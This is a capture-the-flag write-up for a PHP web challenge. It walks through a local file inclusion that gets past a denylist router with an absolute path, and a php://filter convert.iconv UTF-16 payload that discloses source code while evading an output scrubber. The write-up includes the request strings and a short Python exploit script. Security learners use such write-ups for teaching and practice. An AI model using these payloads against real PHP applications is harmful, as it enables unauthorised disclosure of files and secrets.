# Open Book: Redacted

Web, hard, 500 pts. LFI with an output filter on top. Last challenge I did, right before the window closed.

Flag: `rectf26{2175e5f7fb9f9096c06f0b70832dd81c}`

## What it is

A PHP handbook viewer with a `?page=` router that includes whatever page you ask for. Two layers in the way since the router blocks the obvious LFI tricks and every response gets scrubbed for anything flag-shaped before it leaves. Target is a secret one dir above the document root.

## Recon

`/?page=runbook` leaked the layout so docroot is `/var/www/html` and the secret is `/var/www/flag.php` (one dir up). There was also a hint about a "health endpoint that reads the secret directly" but that was a decoy since no such path actually exists.

Figuring out the router:
- `?page=runbook` renders
- `?page=runbook.php` -> empty so it appends `.php` itself
- `?page=foo` -> empty so it's a denylist not an allowlist (unknown names pass and the include just fails quietly)
- `?page=php://filter/` -> 500, meaning PHP actually reached the wrapper so `allow_url_include` is on
- `?page=php://filter/convert.base64-encode/...` -> blocked so the denylist catches `base64`
- `data:`, `file:///`, `expect://`, `..` -> all blocked

So it's `include($page . '.php')` with allow_url_include on and a denylist of `..` and `data:` and `base64` and so on. Encoded dots got rejected too so the check runs on the decoded value.

## Layer 1, reaching the file

Didn't even need `..`. The runbook gave the absolute path and `/` isn't blocked:

```
?page=/var/www/flag  ->  include("/var/www/flag.php")
```

That returned `rectf26{redacted}`. So the file got read and run fine but the output scrubber ate the flag. That's layer 2.

## Layer 2, the scrubber (the hard part)

The included flag.php runs `echo "rectf26{...}"` and an output filter replaces the flag with `redacted` before sending. The usual base64 trick to turn execution into source disclosure is blocked since the denylist catches base64. The filter they forgot about is `convert.iconv`:

```
?page=php://filter/convert.iconv.UTF-8.UTF-16/resource=/var/www/flag
```

This beats both layers at once:
- the router appends `.php` so the resource becomes `/var/www/flag.php`, the real file
- iconv converts the source to UTF-16, which starts `FF FE 3C 00 3F 00 ...`. There's no `<?php` tag in that (it's `<` then a null byte) so PHP doesn't execute it and just echoes the source, which is the source disclosure.
- in UTF-16 the flag is `r\0e\0c\0t\0f\0...` so the scrubber's ASCII regex for `rectf26{...}` can't match it.

Then decode UTF-16 on my side and the flag's right there:

```python
import http.client, re
c = http.client.HTTPConnection("chall.ctf.onl", 33958)
c.request("GET", "/?page=php://filter/convert.iconv.UTF-8.UTF-16/resource=/var/www/flag")
body = c.getresponse().read()
print(re.search(r"rectf26\{[^}]*\}", body.decode("utf-16")).group(0))
```

```
rectf26{2175e5f7fb9f9096c06f0b70832dd81c}
```

Flag: `rectf26{2175e5f7fb9f9096c06f0b70832dd81c}`

## Notes

A denylist include is just LFI and you don't need `..` if you have an absolute path and `/` is allowed. For the output scrubber, php://filter with iconv does double duty because it turns execution into source disclosure and it re-encodes the flag so the ASCII regex misses it. base64 was blocked but iconv wasn't. Also the "health endpoint" hint was bait so verify a hinted path before sinking time into it.
